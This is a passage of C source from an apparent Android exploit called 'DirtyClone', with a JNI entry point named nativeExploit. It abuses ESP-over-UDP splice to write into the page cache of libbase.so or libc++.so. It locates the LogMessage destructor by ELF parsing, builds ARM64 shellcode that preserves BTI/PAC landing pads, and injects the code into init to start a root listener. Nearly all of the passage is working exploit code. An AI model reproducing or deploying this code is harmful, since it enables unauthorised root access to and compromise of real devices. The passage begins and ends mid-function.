        close(pipefd[0]); close(pipefd[1]);
        return -1;
    }

    /* 9. splice pipe -> UDP.  On some kernels the UDP splice returns after
     * the page-cache-backed fragment and leaves the small ICV tail in the
     * pipe, so drive it to completion rather than treating a short return
     * as a failure (the page-cache write itself already happened). */
    int esp_total = ESP_HDR_LEN + CBC_IV_LEN + CBC_CT_LEN + icv_len;
    int sent = 0;
    while (sent < esp_total) {
        ret = splice(pipefd[0], NULL, udp_sock, NULL, esp_total - sent, 0);
        if (ret < 0) {
            if (errno == EINTR) continue;
            int splice_err = errno;
            uint8_t tmp[128];
            ssize_t got = read(pipefd[0], tmp, sizeof(tmp));
            ssize_t w = got > 0 ? write(udp_sock, tmp, (size_t)got) : -1;
            log_append("  ERROR: splice(pipe->udp): %zd (%s); write()=%zd (%s)\n",
                       ret, strerror(splice_err), w,
                       w < 0 ? strerror(errno) : "ok");
            close(pipefd[0]); close(pipefd[1]);
            return -1;
        }
        if (ret == 0) break;
        sent += (int)ret;
    }
    if (sent != esp_total) {
        log_append("  ERROR: splice(pipe->udp) short: %d/%d\n", sent, esp_total);
        close(pipefd[0]); close(pipefd[1]);
        return -1;
    }

    close(pipefd[0]);
    close(pipefd[1]);
    return 1;  /* success: block write dispatched (always 1, never 0 â€” skip optimization removed) */
}

/* â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•
 * Verification via mmap
 * â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â• */

static int verify_write(const char *filepath, int file_offset,
                        const uint8_t *expected, int expected_len) {
    int fd = open(filepath, O_RDONLY);
    if (fd < 0) {
        log_append("Verify: open failed: %s\n", strerror(errno));
        return -1;
    }

    int page_size = getpagesize();
    int page_start = (file_offset / page_size) * page_size;
    int page_offset = file_offset - page_start;
    int map_len = page_size;
    /* If we span a page boundary, map an extra page */
    if (page_offset + expected_len > page_size)
        map_len += page_size;

    void *map = mmap(NULL, map_len, PROT_READ, MAP_SHARED, fd, page_start);
    if (map == MAP_FAILED) {
        log_append("Verify: mmap failed: %s\n", strerror(errno));
        close(fd);
        return -1;
    }

    uint8_t *data = (uint8_t *)map + page_offset;

    int match_count = 0;
    for (int i = 0; i < expected_len; i++) {
        if (data[i] == expected[i])
            match_count++;
    }

    log_append("Verified: %d/%d bytes match\n", match_count, expected_len);
    if (match_count < expected_len) {
        int shown = 0;
        for (int i = 0; i < expected_len; i++) {
            if (data[i] != expected[i]) {
                if (shown == 0)
                    log_append("First mismatch at byte %d\n", i);
                log_append("  byte %d: got 0x%02X, expected 0x%02X\n",
                           i, data[i], expected[i]);
                if (++shown > 8) {
                    log_append("  (further mismatches suppressed)\n");
                    break;
                }
            }
        }
    }

    int result = (match_count == expected_len) ? 0 : -1;
    munmap(map, map_len);
    close(fd);
    return result;
}

/* â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•
 * UDP Socket Creation
 * â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â• */

static int create_udp_socket(int encap_port, int sender_port) {
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) {
        log_append("ERROR: socket(): %s\n", strerror(errno));
        return -1;
    }
    int opt = 1;
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    /* The XFRM SA's UDP encapsulation template names this source port.  If the
     * ESP packets leave from a different port, the output policy finds no
     * matching SA and splice() fails with EPERM. */
    struct sockaddr_in src;
    memset(&src, 0, sizeof(src));
    src.sin_family = AF_INET;
    src.sin_port = htons((uint16_t)sender_port);
    src.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (sender_port > 0 && bind(sock, (struct sockaddr *)&src, sizeof(src)) < 0)
        log_append("WARNING: bind sender port %d: %s\n", sender_port, strerror(errno));

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(encap_port);
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);

    if (connect(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        log_append("ERROR: connect(): %s\n", strerror(errno));
        close(sock);
        return -1;
    }

    log_append("UDP socket %d -> 127.0.0.1:%d (fd=%d)\n", sender_port, encap_port, sock);
    return sock;
}

/* â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•
 * Payload layout discovery â€” ALL structural offsets are found at runtime
 * by scanning the payload binary. Zero hardcoded offsets.
 * â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â• */

#define ARM64_NOP 0xD503201F  /* ARM64 NOP encoding: HINT #0 (ARMv8-A, C6.2.163) â€” used as placeholder slots in payload template */

/* Payload template layout â€” discovered at runtime by scanning for the longest NOP run in the payload binary */
/* Target symbol names â€” C++ mangled names for android::base::LogMessage::~LogMessage() */
/* libbase logging entry points init calls.  D2/D1 are the LogMessage
 * destructor (the preferred, smallest target); LogLine is a larger fallback for
 * builds where the destructor is too small to host the relay. */
static const char *TARGET_SYMBOLS[] = {
    "_ZN7android4base10LogMessageD2Ev",
    "_ZN7android4base10LogMessageD1Ev",
    "_ZN7android4base10LogMessage7LogLineEPKcjNS0_11LogSeverityES3_S3_",
    "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
    NULL
};
/* Target library paths â€” APEX location (Android 12+) is checked first since that is where init loads libbase from; /system fallback for pre-APEX devices */
static const char *LIBBASE_CANDIDATES[] = {
    "/apex/com.android.base/lib64/libbase.so",
    "/system/lib64/libbase.so",
    "/apex/com.android.runtime/lib64/libc++.so",
    "/system/lib64/libc++.so",
    NULL
};

static const char *resolve_libbase_path(void) {
    for (int i = 0; LIBBASE_CANDIDATES[i]; i++) {
        if (access(LIBBASE_CANDIDATES[i], R_OK) == 0) {
            log_append("Resolved libbase: %s\n", LIBBASE_CANDIDATES[i]);
            return LIBBASE_CANDIDATES[i];
        }
    }
    log_append("WARNING: libbase.so not found at any candidate path, defaulting to /system\n");
    return "/system/lib64/libbase.so";
}

/* ARM64 RET instruction: return to address in X30/LR (ARMv8-A, C6.2.209) â€” scanned backward from function end to find epilogue */
#define ARM64_RET 0xd65f03c0

/* â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•
 * ELF-64 Parser: find ~LogMessage destructor dynamically
 * â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â• */

/* ELF parse results â€” all fields discovered dynamically from the .dynsym table and function body scan */
typedef struct {
    uint64_t func_offset;    /* st_value from ELF .dynsym â€” file offset where ~LogMessage starts */
    uint64_t func_size;      /* st_size from ELF .dynsym â€” total function body in bytes */
    uint8_t  prologue[28];   /* prologue instructions (up to 7) â€” read from function body after BTI/PAC skip, count matched to epilogue */
    int      prologue_count; /* number of prologue instructions â€” discovered by counting epilogue instructions backward from RET */
    int      ret_offset;     /* byte offset of RET/RETAA/RETAB from function start â€” found by backward scan from function end */
    int      found;          /* 1 if ~LogMessage symbol was found in .dynsym, 0 otherwise */
    int      bti_skip;       /* 4 if function starts with BTI/PAC landing pad (must be preserved), else 0 */
    uint32_t word0;          /* first instruction of function â€” determines Phase 1 strategy (PACIASP/PACIBSP/BTI/none) */
} elf_result_t;

static int parse_elf_find_logmessage(const char *path, elf_result_t *result,
                                      int max_slots, int payload_size) {
    memset(result, 0, sizeof(*result));

    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        log_append("ELF: open(%s) failed: %s\n", path, strerror(errno));
        return -1;
    }

    /* Get file size */
    struct stat st;
    if (fstat(fd, &st) < 0) {
        log_append("ELF: fstat failed: %s\n", strerror(errno));
        close(fd);
        return -1;
    }
    size_t file_size = (size_t)st.st_size;
    log_append("ELF: %s size = %zu bytes\n", path, file_size);

    /* Map entire file */
    void *map = mmap(NULL, file_size, PROT_READ, MAP_PRIVATE, fd, 0);
    if (map == MAP_FAILED) {
        log_append("ELF: mmap failed: %s\n", strerror(errno));
        close(fd);
        return -1;
    }

    uint8_t *base = (uint8_t *)map;

    /* Validate ELF magic */
    Elf64_Ehdr *ehdr = (Elf64_Ehdr *)base;
    if (ehdr->e_ident[EI_MAG0] != ELFMAG0 ||
        ehdr->e_ident[EI_MAG1] != ELFMAG1 ||
        ehdr->e_ident[EI_MAG2] != ELFMAG2 ||
        ehdr->e_ident[EI_MAG3] != ELFMAG3) {
        log_append("ELF: bad magic\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    if (ehdr->e_ident[EI_CLASS] != ELFCLASS64) {
        log_append("ELF: not 64-bit\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    log_append("ELF: valid ELF64, %d section headers at 0x%llx\n",
               ehdr->e_shnum, (unsigned long long)ehdr->e_shoff);

    /* Find .dynsym and .dynstr sections */
    Elf64_Shdr *shdr_table = (Elf64_Shdr *)(base + ehdr->e_shoff);
    Elf64_Shdr *dynsym_shdr = NULL;
    Elf64_Shdr *dynstr_shdr = NULL;

    for (int i = 0; i < ehdr->e_shnum; i++) {
        if (shdr_table[i].sh_type == SHT_DYNSYM) {
            dynsym_shdr = &shdr_table[i];
            /* sh_link points to the associated string table */
            if (dynsym_shdr->sh_link < (uint32_t)ehdr->e_shnum) {
                dynstr_shdr = &shdr_table[dynsym_shdr->sh_link];
            }
            break;
        }
    }

    if (!dynsym_shdr || !dynstr_shdr) {
        log_append("ELF: .dynsym or .dynstr not found\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    log_append("ELF: .dynsym at 0x%llx, %llu entries\n",
               (unsigned long long)dynsym_shdr->sh_offset,
               (unsigned long long)(dynsym_shdr->sh_size / dynsym_shdr->sh_entsize));

    /* Scan symbols: pick the highest-priority candidate that can host the
     * relay, otherwise the largest candidate. */
    const char *dynstr = (const char *)(base + dynstr_shdr->sh_offset);
    int sym_count = (int)(dynsym_shdr->sh_size / dynsym_shdr->sh_entsize);
    Elf64_Sym *syms = (Elf64_Sym *)(base + dynsym_shdr->sh_offset);

    {
        int best_score = -1000;
        for (int i = 0; i < sym_count; i++) {
            if (syms[i].st_name == 0 || syms[i].st_value == 0 || syms[i].st_size == 0)
                continue;
            const char *name = dynstr + syms[i].st_name;
            int prio = -1;
            for (int k = 0; TARGET_SYMBOLS[k]; k++) {
                if (strcmp(name, TARGET_SYMBOLS[k]) == 0) { prio = k; break; }
            }
            if (prio < 0) continue;
            int fits = syms[i].st_size >= (uint64_t)(payload_size + 80);
            int score = (fits ? 100 : 0) - prio;
            if (score > best_score) {
                best_score = score;
                result->func_offset = syms[i].st_value;
                result->func_size = syms[i].st_size;
                result->found = 1;
                log_append("ELF: FOUND %s\n", name);
                log_append("ELF:   offset = 0x%llx\n",
                           (unsigned long long)result->func_offset);
                log_append("ELF:   size   = %llu bytes%s\n",
                           (unsigned long long)result->func_size,
                           fits ? "" : " (may be too small)");
            }
        }
    }

    if (!result->found) {
        log_append("ELF: ~LogMessage destructor NOT FOUND in .dynsym\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    /* Detect BTI landing pad at function entry (ARMv8.5-A).
     * BTI c/j/jc AND PACIASP/PACIBSP are all valid landing pads for BLR.
     * We must preserve word 0 and shift the payload to word 1. */
    memcpy(&result->word0, base + result->func_offset, 4);
    if (result->word0 == 0xD503245F ||  /* BTI c  (HINT #34, ARMv8.5-A) â€” landing pad for indirect CALL (BLR) */
        result->word0 == 0xD503249F ||  /* BTI j  (HINT #36, ARMv8.5-A) â€” landing pad for indirect JUMP (BR) */
        result->word0 == 0xD50324DF ||  /* BTI jc (HINT #38, ARMv8.5-A) â€” landing pad for both BR and BLR */
        result->word0 == 0xD503233F ||  /* PACIASP (HINT #25, ARMv8.3-A) â€” sign X30 with SP using key A, also valid BTI landing pad */
        result->word0 == 0xD503237F) {  /* PACIBSP (HINT #27, ARMv8.3-A) â€” sign X30 with SP using key B */
        result->bti_skip = 4;
        const char *name = (result->word0 == 0xD503233F) ? "PACIASP" :
                           (result->word0 == 0xD503237F) ? "PACIBSP" : "BTI";
        log_append("ELF: %s (0x%08x) at entry â€” preserving word 0\n", name, result->word0);
    } else {
        result->bti_skip = 0;
        log_append("ELF: No BTI/PAC landing pad at entry (word0=0x%08x)\n", result->word0);
    }

    /* Re-frag detection: look for this payload's fixed entry pair
     * (mov x8,#__NR_getuid ; svc #0) near the top of the function body.
     * If present, a previous DirtyClone frag is still live in the page cache
     * and re-fragging would compute CBC IVs from payload bytes (garbage) and
     * can crash init. */
    {
        int body = result->bti_skip;
        int limit = (int)result->func_size - 8;
        if (limit > 64) limit = 64;
        for (int off = body; off <= limit; off += 4) {
            uint32_t a, b;
            memcpy(&a, base + result->func_offset + off, 4);
            memcpy(&b, base + result->func_offset + off + 4, 4);
            if (a == 0xD28015C8u && b == 0xD4000001u) {
                log_append("FATAL: ~LogMessage already carries the DirtyClone payload (+%d)\n", off);
                log_append("Re-fragging would corrupt the page cache and can kill init.\n");
                log_append("Reboot to clear the page cache, then try again.\n");
                flush_to_ui("[ERR] Page cache already fragged â€” reboot first!\n");
                munmap(map, file_size);
                close(fd);
                return -1;
            }
        }
    }

    /* Final fit is checked by the caller once the prologue/epilogue are known. */

    /* Find RET instruction by scanning backward from function end */
    result->ret_offset = -1;
    uint8_t *func_start = base + result->func_offset;
    int func_words = (int)(result->func_size / 4);
    for (int w = func_words - 1; w >= 0; w--) {
        uint32_t insn;
        memcpy(&insn, func_start + w * 4, 4);
        if (insn == ARM64_RET) {
            result->ret_offset = w * 4;
            break;
        }
    }

    if (result->ret_offset < 0) {
        /* Try RETAA/RETAB (ARMv8.3-A PAuth variants) */
        for (int w = func_words - 1; w >= 0; w--) {
            uint32_t insn;
            memcpy(&insn, func_start + w * 4, 4);
            /* RETAA = 0xd65f0bff (ARMv8.3-A) â€” authenticate X30 with key A then return; RETAB = 0xd65f0fff â€” same with key B */
            if (insn == 0xd65f0bff || insn == 0xd65f0fff) {
                result->ret_offset = w * 4;
                log_append("ELF: found RETAA/RETAB at +%d\n", result->ret_offset);
                break;
            }
        }
    }

    if (result->ret_offset < 0) {
        log_append("ELF: RET instruction NOT FOUND in function body\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    log_append("ELF: RET at function+%d (0x%x)\n",
               result->ret_offset, result->ret_offset);

    /* Dynamically count epilogue instructions by scanning backward from RET.
     * Must recognize ALL compiler-generated epilogue patterns. */
    int epi_count = 0;
    for (int w = (result->ret_offset / 4) - 1; w >= 0 && epi_count < max_slots; w--) {
        uint32_t insn;
        memcpy(&insn, func_start + w * 4, 4);
        int is_epi = 0;
        /* LDP 64-bit: bits[31:22] identify the addressing mode. 0x2A5=signed-offset, 0x2A7=pre-indexed, 0x2A3=post-indexed */
        uint32_t opc = (insn >> 22) & 0x3FF;  /* Extract bits[31:22] â€” LDP/STP addressing mode field */
        if (opc == 0x2A5 || opc == 0x2A7 || opc == 0x2A3)  /* LDP X-reg: signed-offset (A94xxxxx), pre-indexed (A9Cxxxxx), post-indexed (A8Cxxxxx) */
            is_epi = 1;
        /* LDR 64-bit: unsigned offset (F94xxxxx), pre-indexed (F84xx0Cxx), post-indexed (F84xx04xx) */
        if ((insn >> 22) == (0xF9400000 >> 22) ||
            (insn & 0xFFE00C00) == 0xF8400C00 ||   /* pre-indexed: mask isolates size+opc+addressing-mode bits, 0xC00 = pre-index encoding */
            (insn & 0xFFE00C00) == 0xF8400400)      /* post-indexed: 0x400 = post-index encoding */
            is_epi = 1;
        /* ADD SP, SP, #imm â€” mask 0xFF0003FF: bits[31:24]=opcode+sf, bits[9:0]=Rd+Rn=SP(31). Matches stack deallocation */
        if ((insn & 0xFF0003FF) == 0x910003FF)
            is_epi = 1;
        /* ADD SP, X29, #imm â€” mask 0xFFC003FF: bits[31:22]=opcode, bits[9:0]=Rd=SP+Rn=X29. Restores SP from frame pointer */
        if ((insn & 0xFFC003FF) == 0x910003BF)
            is_epi = 1;
        /* AUTIASP (0xD50323BF, HINT #29) â€” authenticate X30 with key A; AUTIBSP (0xD50323FF, HINT #31) â€” key B */
        if (insn == 0xD50323BF || insn == 0xD50323FF)
            is_epi = 1;
        if (!is_epi) break;
        epi_count++;
    }
    if (epi_count < 2 || epi_count > max_slots) {
        log_append("ELF: Unexpected epilogue count %d (expected 2-%d). Aborting.\n",
                   epi_count, max_slots);
        munmap(map, file_size);
        close(fd);
        return -1;
    }
    result->prologue_count = epi_count;
    log_append("ELF: Epilogue is %d instructions (dynamically discovered)\n", epi_count);

    /* Read prologue instructions AFTER BTI/PAC landing pad.
     * Count is now known from the epilogue scan above. */
    int pro_off = result->bti_skip;
    int pro_bytes = result->prologue_count * 4;
    if (pro_bytes > (int)sizeof(result->prologue)) {
        log_append("ELF: prologue %d bytes exceeds buffer %d\n",
                   pro_bytes, (int)sizeof(result->prologue));
        munmap(map, file_size);
        close(fd);
        return -1;
    }
    if (result->func_offset + pro_off + pro_bytes <= file_size) {
        memcpy(result->prologue, func_start + pro_off, pro_bytes);
        log_append("ELF: live prologue (%d bytes / %d insns from +%d):\n  ",
                   pro_bytes, result->prologue_count, pro_off);
        for (int i = 0; i < pro_bytes; i++) {
            log_append("%02X ", result->prologue[i]);
            if (i == 15) log_append("\n  ");
        }
        log_append("\n");
        for (int j = 0; j < result->prologue_count; j++) {
            uint32_t insn;
            memcpy(&insn, result->prologue + j * 4, 4);
            log_append("  prologue[%d]: 0x%08x\n", j, insn);
        }
    } else {
        log_append("ELF: prologue read out of bounds\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    int epi_start = result->ret_offset - epi_count * 4;
    int payload_end = payload_size + result->bti_skip;
    if (epi_start > payload_end) {
        log_append("ELF: Epilogue at function+%d (past payload end at +%d â€” SAFE)\n",
                   epi_start, payload_end);
        for (int j = 0; j < epi_count; j++) {
            uint32_t einsn;
            memcpy(&einsn, func_start + epi_start + j * 4, 4);
            log_append("  epilogue[%d]: 0x%08x\n", j, einsn);
        }
    } else {
        log_append("ELF: Epilogue at +%d overlaps payload zone (+%d) â€” OK, payload has own restore\n",
                   epi_start, payload_end);
    }

    munmap(map, file_size);
    close(fd);
    return 0;
}

/* â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•
 * ARM64 B (unconditional branch) encoding
 * B +offset: 0x14 | (imm26 & 0x3FFFFFF)
 * imm26 = offset_bytes / 4
 * â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â• */

static uint32_t encode_arm64_b(int32_t offset_bytes) {
    int32_t imm26 = offset_bytes / 4;
    return 0x14000000 | (imm26 & 0x03FFFFFF);
}

/* Turn one prologue save instruction into its matching restore instruction. */
static uint32_t invert_prologue_insn(uint32_t insn) {
    /* STP pre-index (64-bit): 0xA98xxxxx -> LDP post-index 0xA8Cxxxxx, imm7 negated */
    if ((insn & 0xFFC00000) == 0xA9800000) {
        uint32_t rt  = insn & 0x1F;
        uint32_t rn  = (insn >> 5) & 0x1F;
        uint32_t rt2 = (insn >> 10) & 0x1F;
        int32_t imm7 = (int32_t)((insn >> 15) & 0x7F);
        if (imm7 & 0x40) imm7 -= 0x80;
        return 0xA8800000u | ((uint32_t)((-imm7) & 0x7F) << 15) | (rt2 << 10) | (rn << 5) | rt;
    }
    /* STP signed offset (64-bit): 0xA90xxxxx -> LDP signed offset 0xA94xxxxx */
    if ((insn & 0xFFC00000) == 0xA9000000)
        return 0xA9400000u | (insn & 0x003FFFFFu);
    /* SUB sp, sp, #imm -> ADD sp, sp, #imm */
    if ((insn & 0xFF8003FF) == 0xD10003FF)
        return 0x910003FFu | (((insn >> 10) & 0xFFF) << 10);
    /* MOV xN, sp -> MOV sp, xN */
    if ((insn & 0xFFC003FF) == 0x910003E0) {
        uint32_t rd = insn & 0x1F;
        return 0x910003E0u | (rd << 5) | 31;
    }
    return 0xD503201F;  /* NOP */
}

/* â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•
 * JNI Entry Point
 * â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â• */

JNIEXPORT jstring JNICALL
Java_com_dirty_clone_Native_nativeExploit(
    JNIEnv *env, jobject thiz, jint encapPort, jint spiValue,
    jbyteArray jPayloadTemplate, jbyteArray jKeyMaterial,
    jint hmacTruncBytes, jint senderPort, jobject callback)
{
    (void)thiz;
    log_clear();
    uint8_t *payload = NULL;
    uint8_t *original = NULL;
    int payload_size = 0;
    double total_write_time = 0;
    int writes_ok = 0, writes_fail = 0;

    g_crash_log_fp = fopen("/sdcard/dirtyclone.log", "w");

    /* If the listener is already up, skip the frag entirely. */
    if (probe_relay(0)) {
        log_append("DirtyClone relay already running on @dfi_init\n");
        flush_to_ui("[WH]\nRoot listener already active.\n");
        jstring result = (*env)->NewStringUTF(env, g_log);
        return result;
    }

    g_env = env;
    g_callback = callback;
    g_appendLog_mid = NULL;
    if (callback) {
        jclass cbClass = (*env)->GetObjectClass(env, callback);
        if (cbClass) {
            g_appendLog_mid = (*env)->GetMethodID(env, cbClass, "onNativeProgress",
                                                   "(Ljava/lang/String;)V");
        }
    }

    /* â”€â”€â”€ Load the init-side core payload (position independent, ~0.5 KB) â”€â”€â”€ */
    jsize core_len = (*env)->GetArrayLength(env, jPayloadTemplate);
    if (core_len < 64 || (core_len % 4) != 0) {
        log_append("ERROR: core payload size %d invalid\n", (int)core_len);
        goto dfi_done;
    }
    int core_size = (int)core_len;
    uint8_t *core = (uint8_t *)malloc(core_size);
    if (!core) {
        log_append("ERROR: malloc(%d) failed\n", core_size);
        goto dfi_done;
    }
    (*env)->GetByteArrayRegion(env, jPayloadTemplate, 0, core_size, (jbyte *)core);
    log_append("Core payload loaded: %d bytes\n", core_size);
    g_payload_bytes = core;
    g_payload_byte_count = core_size;

    int icv_len = (int)hmacTruncBytes;  /* ICV (Integrity Check Value) length â€” HMAC-SHA256 truncated to this many bytes per RFC 4303 Section 2.6; passed from Java based on SA config */
    if (icv_len < 4 || icv_len > 32) {
        log_append("ERROR: HMAC truncation %d bytes invalid\n", icv_len);
        goto dfi_done;
    }
    log_append("HMAC ICV length: %d bytes\n", icv_len);

    /* â”€â”€â”€ STEP A: ELF Parse libbase.so / libc++.so â”€â”€â”€ */
    const char *libbase_path = NULL;
    elf_result_t elf;
    memset(&elf, 0, sizeof(elf));
    for (int ci = 0; LIBBASE_CANDIDATES[ci]; ci++) {
        const char *cand = LIBBASE_CANDIDATES[ci];
        if (access(cand, R_OK) != 0) continue;
        log_append("\n=== STEP A: ELF Parse %s ===\n", cand);
        if (parse_elf_find_logmessage(cand, &elf, 8, core_size) == 0) {
            libbase_path = cand;
            break;
        }
        log_append("ELF: candidate %s did not yield a usable symbol; trying next\n", cand);
    }
    if (!libbase_path) {
        log_append("\nFATAL: ELF parse failed on all candidates. Aborting.\n");
        goto dfi_done;
    }

    int func_file_offset = (int)elf.func_offset;
    int func_size = (int)elf.func_size;
    int ret_off = elf.ret_offset;
    int bti_skip = elf.bti_skip;
    int pro_count = elf.prologue_count;

    log_append("\nSummary:\n");
    log_append("  Function offset: 0x%x (%d)\n", func_file_offset, func_file_offset);
    log_append("  Function size:   %d bytes\n", func_size);
    log_append("  RET at:          function+%d\n", ret_off);
    log_append("  BTI skip:        %d bytes\n", bti_skip);
    log_append("  Prologue:        %d instructions\n", pro_count);

    /* â”€â”€â”€ STEP B: Build the replacement body â”€â”€â”€
     *
     * The payload is self-contained: replay the target's own prologue, run the
     * init-side core, replay a generated epilogue and return.  The original
     * body is never needed, so any function large enough is a valid target â€”
     * no NOP-slotted template and no branch into a stale epilogue.
     */
    log_append("\n=== STEP B: Build replacement body ===\n");

    int has_pac = cpu_has_pac();
    log_append("  CPU PAC support: %s\n", has_pac ? "YES (paca)" : "NO");

    int final_size = pro_count * 8 + core_size + 4;
    if (bti_skip + final_size > func_size) {
        log_append("  FATAL: payload (%d+%d bytes) does not fit in %d-byte function\n",
                   bti_skip, final_size, func_size);
        goto dfi_done;
    }

    payload = (uint8_t *)calloc(1, final_size);
    if (!payload) {
        log_append("  ERROR: malloc(%d) failed\n", final_size);
        goto dfi_done;
    }
    payload_size = final_size;

    /* 1. live prologue: exactly the instructions the real function saves */
    memcpy(payload, elf.prologue, pro_count * 4);

    /* 2. init-side core */
    memcpy(payload + pro_count * 4, core, core_size);

    /* 3. generated epilogue: reverse order, inverted instructions */
    {
        uint8_t *epi = payload + pro_count * 4 + core_size;
        for (int i = 0; i < pro_count; i++) {
            uint32_t insn, inv;
            memcpy(&insn, elf.prologue + (pro_count - 1 - i) * 4, 4);
            inv = invert_prologue_insn(insn);
            memcpy(epi + i * 4, &inv, 4);
            log_append("  epilogue[%d]: 0x%08x <- 0x%08x\n", i, inv, insn);
        }
    }

    /* 4. return, matching the entry landing pad */
    {
        uint32_t ret_insn = ARM64_RET;
        if (elf.word0 == 0xD503233F)      ret_insn = has_pac ? 0xD65F0BFF : ARM64_RET; /* RETAA */
        else if (elf.word0 == 0xD503237F) ret_insn = has_pac ? 0xD65F0FFF : ARM64_RET; /* RETAB */
        memcpy(payload + final_size - 4, &ret_insn, 4);
        log_append("  return: 0x%08x\n", ret_insn);
    }

    /* Phase 1 safety instruction: make ~LogMessage return immediately while the
     * rest of the body is written.  With a landing pad (BTI/PAC) the pad stays
     * and word 1 becomes the return; otherwise word 0 branches to the real RET. */
    uint32_t phase1_enc;
    if (bti_skip) {
        if (elf.word0 == 0xD503233F && has_pac)      phase1_enc = 0xD65F0BFF; /* RETAA */
        else if (elf.word0 == 0xD503237F && has_pac) phase1_enc = 0xD65F0FFF; /* RETAB */
        else                                          phase1_enc = ARM64_RET;
        log_append("  Phase 1 (pad preserved, word1=0x%08x)\n", phase1_enc);
    } else {
        phase1_enc = encode_arm64_b(ret_off);
        log_append("  Phase 1 (B-to-ret 0x%08x, disp=%d)\n", phase1_enc, ret_off);
    }

    log_append("  Final payload: %d bytes (+%d landing pad), function %d bytes\n",
               final_size, bti_skip, func_size);

    /* â”€â”€â”€ STEP C: CBC IV Computation â”€â”€â”€ */
    log_append("\n=== STEP C: CBC IV Setup ===\n");

    /* Emit hex dump of payload bytes */
    {
        char hexline[256];
        int hpos = 0;
        hpos += snprintf(hexline + hpos, sizeof(hexline) - hpos, "[SC]  Shellcode (%d bytes):\n", payload_size);
        flush_to_ui(hexline);
        __android_log_print(ANDROID_LOG_DEBUG, TAG, "%s", hexline);

        for (int row = 0; row < payload_size; row += 16) {
            hpos = 0;
            hpos += snprintf(hexline + hpos, sizeof(hexline) - hpos, "[SC]  %04x: ", row);
            int end = row + 16;
            if (end > payload_size) end = payload_size;
            for (int b = row; b < end; b++) {
                hpos += snprintf(hexline + hpos, sizeof(hexline) - hpos, "%02x ", payload[b]);
            }
            hpos += snprintf(hexline + hpos, sizeof(hexline) - hpos, "\n");
            flush_to_ui(hexline);
            __android_log_print(ANDROID_LOG_DEBUG, TAG, "%s", hexline);
        }
        flush_to_ui("    CBC IV computation â€” deterministic, zero brute force\n\n");
        __android_log_print(ANDROID_LOG_DEBUG, TAG, "CBC IV computation...");
    }

    /* Extract 64-byte key material from Java (32 bytes AES key + 32 bytes HMAC key) */
    jsize key_mat_len = (*env)->GetArrayLength(env, jKeyMaterial);
    if (key_mat_len != 64) {
